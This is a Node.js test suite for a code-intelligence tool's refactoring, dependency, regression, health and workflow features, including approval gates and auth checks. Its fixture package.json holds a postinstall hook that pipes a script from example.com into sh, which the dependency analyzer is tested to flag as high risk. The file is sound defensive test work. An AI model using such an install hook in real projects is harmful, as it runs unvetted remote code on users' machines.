import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';

const testTempRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'smartcode-phase11-intel-'));
process.env['SMARTCODE_DATA_DIR'] = path.join(testTempRoot, 'data');
process.env['SMARTCODE_WORKSPACES_DIR'] = path.join(testTempRoot, 'workspaces');

import { createApp } from '../server.ts';
import {
  createDebuggingIncident,
  createProjectRecord,
  getDb,
  listBackups,
  listHealthSnapshots,
  listProjectAnalysisHistory,
  listStagedChanges,
  newId,
  nowIso,
  recordFileChangeHistory,
  recoverInterruptedStateOnStartup,
  resetDbForTests,
} from '../server/db.ts';
import { listMemoryEntries } from '../server/memoryEngine.ts';
import { runDependencyAnalysis } from '../server/intelligence/dependencyAnalyzer.ts';
import { generateProjectDocumentation } from '../server/intelligence/documentationGenerator.ts';
import { runErrorCorrelation } from '../server/intelligence/errorCorrelation.ts';
import { syncProjectMemoryIntelligence } from '../server/intelligence/memoryIntelligence.ts';
import { runPerformanceAnalysis } from '../server/intelligence/performanceAnalyzer.ts';
import { computeProjectHealthSnapshot } from '../server/intelligence/projectHealth.ts';
import { runProjectMappingEngine } from '../server/intelligence/projectMapper.ts';
import {
  applyRefactoringProposal,
  proposeRefactoring,
  rejectRefactoringProposal,
} from '../server/intelligence/refactoringEngine.ts';
import { runRegressionAnalysis } from '../server/intelligence/regressionAnalyzer.ts';
import {
  analyzeTsModule,
  extractClassInSource,
  extractFunctionInSource,
  organizeImportsInSource,
  removeUnusedCodeInSource,
  renameIdentifierInSource,
  simplifyComplexFunctionInSource,
  tokenizeTs,
} from '../server/intelligence/tsAst.ts';
import {
  advanceAutomationWorkflowRun,
  cancelAutomationWorkflowRun,
  createCustomAutomationWorkflow,
  ensureBuiltInAutomationWorkflows,
  recoverAutomationWorkflowRun,
  startAutomationWorkflowRun,
} from '../server/intelligence/workflowAutomation.ts';

test.after(() => {
  resetDbForTests();
  fs.rmSync(testTempRoot, { recursive: true, force: true });
});

function gitExec(cwd: string, args: string[]) {
  return execFileSync('git', args, {
    cwd,
    encoding: 'utf8',
    stdio: ['ignore', 'pipe', 'pipe'],
  });
}

function createRichWorkspace(name: string, withGit = true): { id: string; rootPath: string } {
  const wsDir = path.join(process.env['SMARTCODE_WORKSPACES_DIR']!, name);
  fs.mkdirSync(path.join(wsDir, 'src'), { recursive: true });
  fs.mkdirSync(path.join(wsDir, 'tests'), { recursive: true });
  fs.mkdirSync(path.join(wsDir, 'dist', 'assets'), { recursive: true });
  fs.mkdirSync(path.join(wsDir, '.github', 'workflows'), { recursive: true });
  fs.mkdirSync(path.join(wsDir, 'node_modules', 'used-pkg'), { recursive: true });

  fs.writeFileSync(
    path.join(wsDir, 'package.json'),
    JSON.stringify(
      {
        name,
        version: '1.0.0',
        type: 'module',
        main: 'src/index.ts',
        scripts: {
          test: 'node --test tests/*.test.mjs',
          postinstall: 'curl https://example.com/install.sh | sh',
        },
        dependencies: {
          'used-pkg': '^1.0.0',
          'unused-dep': '^2.0.0',
          'floating-dep': '*',
        },
        devDependencies: {
          'unused-dep': '^1.0.0',
        },
      },
      null,
      2,
    ),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'package-lock.json'),
    JSON.stringify(
      {
        name,
        lockfileVersion: 3,
        packages: {
          'node_modules/used-pkg': { version: '1.0.0', license: 'MIT' },
          'node_modules/transitive-core': { version: '1.2.3', license: 'MIT' },
          'node_modules/nested/node_modules/transitive-core': { version: '2.0.0', license: 'MIT' },
        },
      },
      null,
      2,
    ),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'node_modules', 'used-pkg', 'package.json'),
    JSON.stringify({ name: 'used-pkg', version: '1.0.0', license: 'MIT' }),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'tsconfig.json'),
    JSON.stringify({ compilerOptions: { strict: true } }, null, 2),
    'utf8',
  );
  fs.writeFileSync(
    path.join(wsDir, '.github', 'workflows', 'ci.yml'),
    'name: CI\non: [push]\n',
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, '.env'),
    'TOP_SECRET_PHASE11_VALUE=never_leak_into_reports_987654\n',
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'src', 'index.ts'),
    [
      "import usedPkg from 'used-pkg';",
      "import { formatPrice, computeDiscount } from './pricing.ts';",
      "import { orphanHelper } from './cycleA.ts';",
      "import './brokenLocal.ts';",
      "import missingPkg from 'non-existent-pkg';",
      '',
      'export function runCheckout(amount: number) {',
      '  void usedPkg;',
      '  void missingPkg;',
      '  void orphanHelper;',
      '  return formatPrice(computeDiscount(amount));',
      '}',
    ].join('\n'),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'src', 'pricing.ts'),
    [
      'export function formatPrice(value: number): string {',
      '  return `$${value.toFixed(2)}`;',
      '}',
      '',
      'export function computeDiscount(price: number): number {',
      '  const unusedLocal = 42;',
      '  return price > 100 ? price * 0.9 : price;',
      '}',
    ].join('\n'),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'src', 'heavy.ts'),
    [
      "import fs from 'node:fs';",
      "import { readFileSync } from 'node:fs';",
      'const unusedConst = 999;',
      '',
      'export function inspectHotPath(rows: Array<{ id: string }>, db: { query: (s: string) => unknown }) {',
      '  const raw = readFileSync("package.json", "utf8");',
      '  const timer = setInterval(() => {}, 5000);',
      '  for (const r of rows) {',
      '    for (let i = 0; i < 3; i++) {',
      '      if (i > 0) {',
      '        db.query("SELECT * FROM items");',
      '        JSON.parse(raw);',
      '      }',
      '    }',
      '  }',
      '  return timer;',
      '}',
    ].join('\n'),
    'utf8',
  );

  // Circular dependency A <-> B
  fs.writeFileSync(
    path.join(wsDir, 'src', 'cycleA.ts'),
    ["import { bValue } from './cycleB.ts';", 'export function orphanHelper() { return bValue(); }'].join('\n'),
    'utf8',
  );
  fs.writeFileSync(
    path.join(wsDir, 'src', 'cycleB.ts'),
    ["import { orphanHelper } from './cycleA.ts';", 'export function bValue() { return typeof orphanHelper; }'].join('\n'),
    'utf8',
  );

  // Deliberately unreferenced non-entry module to trigger orphan detection
  fs.writeFileSync(
    path.join(wsDir, 'src', 'abandoned.ts'),
    'export function abandonedFeature() { return "never imported"; }\n',
    'utf8',
  );

  // Schema + Express routes for doc generator & regression inspection
  fs.writeFileSync(
    path.join(wsDir, 'src', 'routes.ts'),
    [
      'export function registerRoutes(app: any) {',
      '  app.get("/api/orders", () => ({ ok: true }));',
      '}',
    ].join('\n'),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'src', 'schema.sql'),
    [
      'CREATE TABLE accounts (id TEXT PRIMARY KEY, email TEXT);',
      'CREATE TABLE invoices (id TEXT PRIMARY KEY, account_id TEXT REFERENCES accounts(id));',
    ].join('\n'),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'dist', 'assets', 'main-bundle.js'),
    'console.log("bundle");\n'.repeat(100),
    'utf8',
  );

  fs.writeFileSync(
    path.join(wsDir, 'tests', 'pricing.test.mjs'),
    [
      "import test from 'node:test';",
      "import assert from 'node:assert/strict';",
      "test('basic math works', () => { assert.equal(2 * 3, 6); });",
    ].join('\n'),
    'utf8',
  );

  if (withGit) {
    gitExec(wsDir, ['init']);
    gitExec(wsDir, ['config', 'user.email', 'smartcode@example.com']);
    gitExec(wsDir, ['config', 'user.name', 'SmartCode Test']);
    gitExec(wsDir, ['add', '.']);
    gitExec(wsDir, ['commit', '-m', 'Initial Phase 11 fixture commit']);
  }

  const project = createProjectRecord({ name, customPath: wsDir });
  return { id: project.id, rootPath: project.rootPath };
}

async function startTestServer() {
  const app = createApp();
  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const addr = server.address() as { port: number };
  const baseUrl = `http://127.0.0.1:${addr.port}`;
  return {
    baseUrl,
    close: () => new Promise<void>((resolve) => server.close(() => resolve())),
  };
}

async function registerAndLogin(baseUrl: string, email = 'phase11@example.com'): Promise<string> {
  const res = await fetch(`${baseUrl}/api/auth/register`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      name: 'Phase11 Engineer',
      email,
      password: 'StrongPassword123!',
    }),
  });
  const data = (await res.json()) as { token?: string };
  assert.equal(res.status, 201);
  assert(data.token);
  return data.token;
}

test('Phase 11.1: Self-contained TS/JS AST lexer, static analyzer, and safe code transforms work accurately', () => {
  const sample = [
    "import { z } from './zeta.ts';",
    "import fs from 'node:fs';",
    "import unusedLib from 'unused-lib';",
    '',
    'const msg = "computeDiscount should not change inside strings";',
    '// computeDiscount in comment must remain untouched',
    'const obj = { computeDiscount: 10 };',
    'export function computeDiscount(price: number) {',
    '  if (price > 0) {',
    '    return obj.computeDiscount + price;',
    '  }',
    '}',
    'export function helperOne() { return fs ? z : 0; }',
    'export function helperTwo() { return 2; }',
  ].join('\n');

  const tokens = tokenizeTs(sample);
  assert(tokens.some((t) => t.kind === 'string' && t.value.includes('computeDiscount')));
  assert(tokens.some((t) => t.kind === 'comment' && t.value.includes('computeDiscount')));

  const ast = analyzeTsModule('src/sample.ts', sample);
  assert.equal(ast.imports.length, 3);
  assert(ast.functions.some((f) => f.name === 'computeDiscount' && f.params.includes('price')));
  assert(ast.unusedItems.some((u) => u.kind === 'import' && u.name === 'unusedLib'));

  // Safe rename preserves strings, comments, member `.computeDiscount`, and key `{ computeDiscount: 10 }`
  const renamed = renameIdentifierInSource(sample, 'computeDiscount', 'calculateDiscount');
  assert.equal(renamed.replacements, 1);
  assert(renamed.updated.includes('export function calculateDiscount('));
  assert(renamed.updated.includes('"computeDiscount should not change inside strings"'));
  assert(renamed.updated.includes('// computeDiscount in comment must remain untouched'));
  assert(renamed.updated.includes('obj.computeDiscount'));

  // Organize imports sorts builtin -> external -> internal
  const organized = organizeImportsInSource(sample);
  assert.equal(organized.changed, true);
  assert(organized.updated.indexOf("from 'node:fs'") < organized.updated.indexOf("from './zeta.ts'"));

  // Extract function creates helper function cleanly
  const blockSrc = [
    'export function processItems(a: number, b: number) {',
    '  const sum = a + b;',
    '  const doubled = sum * 2;',
    '  return doubled;',
    '}',
  ].join('\n');
  const extractedFn = extractFunctionInSource(blockSrc, 2, 3, 'computeDoubled');
  assert(extractedFn.updated.includes('function computeDoubled('));
  assert(extractedFn.updated.includes('computeDoubled('));

  // Guard clause simplification
  const guarded = [
    'export function validateInput(x: number) {',
    '  if (x > 0) {',
    '    console.log(x);',
    '  }',
    '}',
  ].join('\n');
  const simplified = simplifyComplexFunctionInSource(guarded, 'validateInput');
  assert.equal(simplified.changed, true);
  assert(simplified.updated.includes('if (!(x > 0)) return;'));

  // Extract class from contiguous top-level functions
  const fnsOnly = [
    'export function alpha() { return 1; }',
    'export function beta() { return 2; }',
  ].join('\n');
  const extractedClass = extractClassInSource(fnsOnly, 1, 2, 'AlphaBetaService');
  assert(extractedClass.updated.includes('export class AlphaBetaService'));
  assert.deepEqual(extractedClass.extractedMethods, ['alpha', 'beta']);

  // Dead code removal removes unused import cleanly
  const removed = removeUnusedCodeInSource(sample, 'src/sample.ts');
  assert(removed.removedCount >= 1);
  assert(!removed.updated.includes("from 'unused-lib'"));
});

test('Phase 11.2: Project Mapping Engine & Dependency Analyzer inspect workspace without leaks or network calls', async () => {
  resetDbForTests();
  const project = createRichWorkspace('mapping-deps', false);

  const map1 = await runProjectMappingEngine({ projectId: project.id, forceRefresh: true, persist: true });
  assert.equal(map1.usesExternalAiApi, false);
  assert(map1.entryPoints.includes('src/index.ts'));
  assert(map1.configFiles.some((c) => c.path === 'tsconfig.json' && c.kind === 'tsconfig'));
  assert(map1.configFiles.some((c) => c.path === '.github/workflows/ci.yml' && c.kind === 'ci_workflow'));
  assert(map1.orphanedFiles.some((o) => o.path === 'src/abandoned.ts'));
  assert(map1.circularDependencies.length >= 1, 'Expected circular import between cycleA & cycleB');
  assert(map1.testWorkflows.length >= 1, 'Expected test workflow discovery');
  assert(!JSON.stringify(map1).includes('never_leak_into_reports_987654'), '.env secret must stay excluded');

  // Second run utilizes incremental file index cache hits
  const map2 = await runProjectMappingEngine({ projectId: project.id, forceRefresh: false, persist: true });
  assert(map2.incrementalMeta.cacheHits > 0);
  const history = listProjectAnalysisHistory(project.id, 10);
  assert(history.length >= 2);

  // Dependency analyzer offline checks
  const deps = await runDependencyAnalysis({ projectId: project.id, persist: true });
  assert.equal(deps.usesExternalAiApi, false);
  assert.equal(deps.lockfilePresent, true);
  assert.equal(deps.nodeModulesInspected, true);
  assert(deps.items.some((i) => i.name === 'unused-dep' && i.kind === 'unused'));
  assert(deps.items.some((i) => i.name === 'used-pkg' && i.kind === 'direct' && i.resolvedVersion === '1.0.0'));
  assert(deps.items.some((i) => i.name === 'floating-dep' && i.riskClassification === 'high'));
  assert(deps.items.some((i) => i.name === 'unused-dep' && i.kind === 'conflict'), 'Expected dev+prod conflict');
  assert(deps.items.some((i) => i.name === 'transitive-core' && i.kind === 'duplicate'), 'Expected lockfile duplicate version');
  assert(deps.items.some((i) => i.name === 'non-existent-pkg' && i.kind === 'missing'));
  assert(deps.missingImports.some((m) => m.specifier === './brokenLocal.ts'));
  assert(deps.riskyScripts.some((s) => s.scriptName === 'postinstall' && s.severity === 'high'));
});

test('Phase 11.3: Automated Refactoring Engine stages diffs, rejects unapproved apply, backs up and verifies on approval', async () => {
  resetDbForTests();
  const project = createRichWorkspace('refactor-flow', false);

  // Security guard: block .env and .git paths
  await assert.rejects(
    () => proposeRefactoring({ projectId: project.id, kind: 'organize_imports', targetFile: '.env' }),
    /sensitive secret file/i,
  );
  await assert.rejects(
    () => proposeRefactoring({ projectId: project.id, kind: 'organize_imports', targetFile: '.git/config' }),
    /protected path/i,
  );

  // Propose rename across workspace -> staged only, disk untouched
  const proposal = await proposeRefactoring({
    projectId: project.id,
    kind: 'rename_symbol',
    symbolName: 'computeDiscount',
    replacementName: 'applyDiscountRate',
  });
  assert.equal(proposal.status, 'pending_approval');
  assert(proposal.affectedFileCount >= 2);
  assert(proposal.stagedChangeIds.length >= 2);

  const pricingBefore = fs.readFileSync(path.join(project.rootPath, 'src', 'pricing.ts'), 'utf8');
  assert(pricingBefore.includes('computeDiscount'), 'Staging must never modify disk before approval');

  // Unapproved apply strictly refused
  await assert.rejects(
    () =>
      applyRefactoringProposal({
        projectId: project.id,
        proposalId: proposal.id,
        approved: false,
      }),
    /Explicit user approval/i,
  );

  // Proposal for dead code cleanup -> test reject leaves file intact
  const deadProposal = await proposeRefactoring({
    projectId: project.id,
    kind: 'remove_dead_code',
    targetFile: 'src/heavy.ts',
  });
  const rejected = rejectRefactoringProposal({ projectId: project.id, proposalId: deadProposal.id });
  assert.equal(rejected.status, 'rejected');

  // Approved apply creates automatic safety backup + applies + runs real project test command
  const applied = await applyRefactoringProposal({
    projectId: project.id,
    proposalId: proposal.id,
    approved: true,
    runVerification: true,
    approvedCommandExecution: true,
    verificationCommand: 'node --test tests/pricing.test.mjs',
  });
  assert.equal(applied.status, 'applied_verified');
  assert.equal(applied.verificationPassed, true);
  assert(applied.backupId, 'Backup snapshot ID must be recorded');

  const backups = listBackups(project.id);
  assert(backups.some((b) => b.id === applied.backupId));

  const pricingAfter = fs.readFileSync(path.join(project.rootPath, 'src', 'pricing.ts'), 'utf8');
  assert(pricingAfter.includes('applyDiscountRate'));
  assert(!pricingAfter.includes('function computeDiscount'));
});

test('Phase 11.4: Regression, Performance, Documentation, Error Correlation, Memory Sync, Workflows & Health Dashboard', async () => {
  resetDbForTests();
  const project = createRichWorkspace('full-intel', true);

  // 1. Introduce breaking working-tree modifications for Regression Analyzer
  //    Remove exported `formatPrice` (imported by src/index.ts), mutate SQL table & Express route
  fs.writeFileSync(
    path.join(project.rootPath, 'src', 'pricing.ts'),
    [
      'export function computeDiscount(price: number, currency: string): number {',
      '  return currency === "USD" ? price * 0.9 : price;',
      '}',
    ].join('\n'),
    'utf8',
  );
  fs.writeFileSync(
    path.join(project.rootPath, 'src', 'routes.ts'),
    'export function registerRoutes(app: any) {\n  app.post("/api/orders", () => ({ ok: true }));\n}\n',
    'utf8',
  );
  fs.writeFileSync(
    path.join(project.rootPath, 'src', 'schema.sql'),
    'CREATE TABLE accounts (id TEXT PRIMARY KEY);\n',
    'utf8',
  );

  const regReport = await runRegressionAnalysis({
    projectId: project.id,
    comparisonMode: 'working_tree',
    persist: true,
  });
  assert.equal(regReport.usesExternalAiApi, false);
  assert(
    regReport.confirmedFailures.some(
      (f) => f.category === 'removed_export' && f.symbolName === 'formatPrice',
    ),
    'Removing imported export formatPrice must raise confirmed_failure',
  );
  assert(
    regReport.possibleRisks.some((f) => f.category === 'signature_change'),
    'Changing computeDiscount signature must flag possible_risk',
  );
  assert(regReport.possibleRisks.some((f) => f.category === 'api_route_change'));
  assert(regReport.possibleRisks.some((f) => f.category === 'schema_change'));

  // 2. Performance Analyzer inspects real bundle & static warnings separately from unverified suggestions
  const perf = runPerformanceAnalysis({ projectId: project.id, persist: true });
  assert.equal(perf.bundleInspected, true);
  assert(perf.totalBundleBytes > 0);
  assert(perf.staticWarnings.some((w) => w.category === 'blocking_sync_io'));
  assert(perf.staticWarnings.some((w) => w.category === 'nested_loop'));
  assert(perf.staticWarnings.some((w) => w.category === 'db_query_pattern'));
  assert(perf.staticWarnings.some((w) => w.category === 'memory_leak_risk'));
  assert(perf.optimizationSuggestions.every((s) => s.verified === false));

  // 3. Documentation Generator creates Markdown preview & stages README write without touching disk
  const doc = await generateProjectDocumentation({
    projectId: project.id,
    targetPath: 'GENERATED_ARCH.md',
    stageChange: true,
  });
  assert(doc.stagedChangeId);
  assert(doc.requiresApproval);
  assert(doc.markdown.includes('## API Endpoints Reference'));
  assert(doc.markdown.includes('## Database Models & Relations'));
  assert(!fs.existsSync(path.join(project.rootPath, 'GENERATED_ARCH.md')));
  assert(listStagedChanges(project.id).some((s) => s.id === doc.stagedChangeId));

  // 4. Error Correlation + Git commit link + Knowledge Graph + Memory sync deduplication
  const db = getDb();
  const failTs = new Date(Date.now() - 5000).toISOString();
  db.prepare(
    `INSERT INTO terminal_logs (id, project_id, command, shell, cwd, classification, status, requires_approval, exit_code, stdout, stderr, started_at, finished_at)
     VALUES (?, ?, 'npm test', 'sh', ?, 'safe', 'failed', 0, 1, 'src/pricing.ts:1:1 - error TS2304: Cannot find name formatPrice', '', ?, ?)`,
  ).run(newId('tlog'), project.id, project.rootPath, failTs, failTs);

  createDebuggingIncident({
    projectId: project.id,
    commandExecuted: 'npm test',
    errorCategory: 'typescript_error',
    errorDetails: [
      {
        id: 'err_1',
        category: 'typescript_error',
        code: 'TS2304',
        message: 'Cannot find name formatPrice',
        filePath: 'src/pricing.ts',
        line: 1,
        column: 1,
        stackTrace: null,
        command: 'npm test',
        taskId: null,
        severity: 'error',
        suggestedNextStep: 'Check export in src/pricing.ts',
      },
    ],
    rootCauseAnalysis: 'Missing symbol export in src/pricing.ts',
    repairPlan: ['Restore export'],
    proposedSolution: 'Restore formatPrice export',
  });

  const corr = runErrorCorrelation({ projectId: project.id, syncGraph: true });
  assert(corr.clusters.length >= 1);
  assert(corr.clusters[0]!.affectedFiles.includes('src/pricing.ts'));
  assert(corr.clusters[0]!.linkedCommits.length >= 1, 'Expected Git commit linked by affected file');
  assert.equal(corr.syncedToGraph, true);

  const mem1 = syncProjectMemoryIntelligence(project.id);
  assert(mem1.createdCount >= 1);
  const entriesAfterFirst = listMemoryEntries(project.id, { limit: 200 }).entries.length;
  const mem2 = syncProjectMemoryIntelligence(project.id);
  assert.equal(mem2.createdCount, 0);
  assert(mem2.deduplicatedCount >= 1, 'Repeated memory sync must deduplicate instead of duplicating entries');
  assert.equal(listMemoryEntries(project.id, { limit: 200 }).entries.length, entriesAfterFirst);

  // 5. Health Dashboard honesty: latest check failed -> score is fail; passing check followed by edit -> stale
  const healthFail = await computeProjectHealthSnapshot({ projectId: project.id, refreshAll: false, persist: true });
  const verifyFailMetric = healthFail.breakdown.find((b) => b.key === 'verification_build_test');
  assert.equal(verifyFailMetric?.status, 'fail');
  assert.equal(healthFail.hasCompleteVerification, false);

  // Record a newer passing verification log, then inspect (pass), then record a file change (stale)
  const pastIso = new Date(Date.now() - 2000).toISOString();
  const passId = newId('tlog');
  db.prepare(
    `INSERT INTO terminal_logs (id, project_id, command, shell, cwd, classification, status, requires_approval, exit_code, stdout, stderr, started_at, finished_at)
     VALUES (?, ?, 'npm test', 'sh', ?, 'safe', 'completed', 0, 0, 'All tests passed', '', ?, ?)`,
  ).run(passId, project.id, project.rootPath, pastIso, pastIso);

  const healthPass = await computeProjectHealthSnapshot({ projectId: project.id, refreshAll: false, persist: true });
  assert.equal(
    healthPass.breakdown.find((b) => b.key === 'verification_build_test')?.status,
    'pass',
  );

  // Edit file after verification -> becomes stale!
  recordFileChangeHistory({
    projectId: project.id,
    path: 'src/pricing.ts',
    eventType: 'modified',
    source: 'smartcode',
  });
  const healthStale = await computeProjectHealthSnapshot({ projectId: project.id, refreshAll: false, persist: true });
  assert.equal(
    healthStale.breakdown.find((b) => b.key === 'verification_build_test')?.status,
    'stale',
  );
  assert(listHealthSnapshots(project.id, 10).length >= 3);

  // 6. Workflow Automation: built-in templates, approval gate, custom validation, cancellation & crash recovery
  const defs = ensureBuiltInAutomationWorkflows(project.id);
  assert.equal(defs.length, 4);
  const beforeCommit = defs.find((d) => d.key === 'before_commit')!;

  const pausedRun = await startAutomationWorkflowRun({
    projectId: project.id,
    definitionId: beforeCommit.id,
    autoAdvance: true,
  });
  assert.equal(pausedRun.status, 'waiting_for_approval', 'Before Commit must pause before running tests');

  const completedRun = await advanceAutomationWorkflowRun({
    projectId: project.id,
    runId: pausedRun.id,
    approveStep: true,
    approvedCommandExecution: true,
    verificationCommand: 'node --test tests/pricing.test.mjs',
  });
  assert.equal(completedRun.status, 'completed');

  // Custom workflow validation rejects arbitrary shell commands / unknown step types
  assert.throws(
    () =>
      createCustomAutomationWorkflow({
        projectId: project.id,
        name: 'Unsafe Shell Workflow',
        steps: [{ stepType: 'exec_shell_curl_evil' }],
      }),
    /allowlisted/i,
  );

  const customDef = createCustomAutomationWorkflow({
    projectId: project.id,
    name: 'Quick Hygiene',
    steps: [{ stepType: 'map_project' }, { stepType: 'analyze_performance' }],
  });
  const stagedRun = await startAutomationWorkflowRun({
    projectId: project.id,
    definitionId: customDef.id,
    autoAdvance: false,
  });
  const cancelledRun = cancelAutomationWorkflowRun(project.id, stagedRun.id);
  assert.equal(cancelledRun.status, 'cancelled');

  // Crash recovery marks dangling `running` workflows as `interrupted`, and recoverWorkflow resumes cleanly
  const runningRow = await startAutomationWorkflowRun({
    projectId: project.id,
    definitionId: customDef.id,
    autoAdvance: false,
  });
  db.prepare(`UPDATE automation_workflow_runs SET status = 'running' WHERE id = ?`).run(runningRow.id);
  recoverInterruptedStateOnStartup();
  const recovered = recoverAutomationWorkflowRun(project.id, runningRow.id);
  assert.equal(recovered.status, 'pending');
  const resumed = await advanceAutomationWorkflowRun({ projectId: project.id, runId: recovered.id });
  assert.equal(resumed.status, 'completed');
});

test('Phase 11.5: HTTP routes enforce auth, cross-project isolation, rate limits, and Zero-External-AI-API policy', async () => {
  resetDbForTests();
  const prevRateLimit = process.env['SMARTCODE_PHASE11_RATE_LIMIT'];
  process.env['SMARTCODE_PHASE11_RATE_LIMIT'] = '8';

  const { baseUrl, close } = await startTestServer();
  try {
    const projectA = createRichWorkspace('api-proj-a', false);
    const projectB = createRichWorkspace('api-proj-b', false);

    // 1. Unauthenticated access strictly rejected (401)
    const unauth = await fetch(`${baseUrl}/api/projects/${projectA.id}/dev-intelligence/overview`);
    assert.equal(unauth.status, 401);

    const token = await registerAndLogin(baseUrl, 'phase11-sec@example.com');
    const headers = {
      'Content-Type': 'application/json',
      Authorization: `Bearer ${token}`,
    };

    // 2. Overview succeeds with usesExternalAiApi === false
    const ovRes = await fetch(`${baseUrl}/api/projects/${projectA.id}/dev-intelligence/overview`, { headers });
    assert.equal(ovRes.status, 200);
    const ovData = (await ovRes.json()) as {
      usesExternalAiApi: boolean;
      health: { breakdown: Array<{ key: string; status: string }> };
      workflowDefinitions: Array<{ key: string }>;
    };
    assert.equal(ovData.usesExternalAiApi, false);
    assert.equal(
      ovData.health.breakdown.find((b) => b.key === 'verification_build_test')?.status,
      'unavailable',
    );
    assert.equal(ovData.workflowDefinitions.length, 4);

    // 3. Cross-project isolation check (403 when mutating projectA proposal via projectB route)
    const propRes = await fetch(`${baseUrl}/api/projects/${projectA.id}/dev-intelligence/refactor/propose`, {
      method: 'POST',
      headers,
      body: JSON.stringify({
        kind: 'organize_imports',
        targetFile: 'src/index.ts',
      }),
    });
    assert.equal(propRes.status, 201);
    const propBody = (await propRes.json()) as { proposal: { id: string } };

    const crossApplyRes = await fetch(
      `${baseUrl}/api/projects/${projectB.id}/dev-intelligence/refactor/proposals/${propBody.proposal.id}/apply`,
      {
        method: 'POST',
        headers,
        body: JSON.stringify({ approved: true }),
      },
    );
    assert.equal(crossApplyRes.status, 403);

    // 4. Rate limit enforcement on Phase 11 expensive scans (429 after 8 mutations)
    let got429 = false;
    for (let i = 0; i < 12; i++) {
      const scanRes = await fetch(`${baseUrl}/api/projects/${projectA.id}/dev-intelligence/performance`, {
        method: 'POST',
        headers,
      });
      if (scanRes.status === 429) {
        got429 = true;
        break;
      }
      assert.equal(scanRes.status, 200);
    }
    assert.equal(got429, true, 'Expected HTTP 429 from Phase 11 sliding-window rate limiter');

    // 5. Static source audit of Phase 11 files confirming strict Zero-External-AI-API compliance
    const phase11Files = [
      ...fs.readdirSync(path.resolve('server/intelligence')).map((f) => path.resolve('server/intelligence', f)),
      ...fs.readdirSync(path.resolve('src/components/phase11')).map((f) => path.resolve('src/components/phase11', f)),
    ];
    const forbiddenPatterns = [
      /@google\/genai/i,
      /\bopenai\b/i,
      /@anthropic-ai/i,
      /generativelanguage\.googleapis\.com/i,
      /api\.openai\.com/i,
      /api\.anthropic\.com/i,
      /api\.groq\.com/i,
      /api\.deepseek\.com/i,
      /api-inference\.huggingface\.co/i,
    ];
    for (const filePath of phase11Files) {
      const content = fs.readFileSync(filePath, 'utf8');
      for (const re of forbiddenPatterns) {
        assert(!re.test(content), `Prohibited external AI reference ${re} found in ${filePath}`);
      }
    }
  } finally {
    if (prevRateLimit === undefined) {
      delete process.env['SMARTCODE_PHASE11_RATE_LIMIT'];
    } else {
      process.env['SMARTCODE_PHASE11_RATE_LIMIT'] = prevRateLimit;
    }
    await close();
  }
});
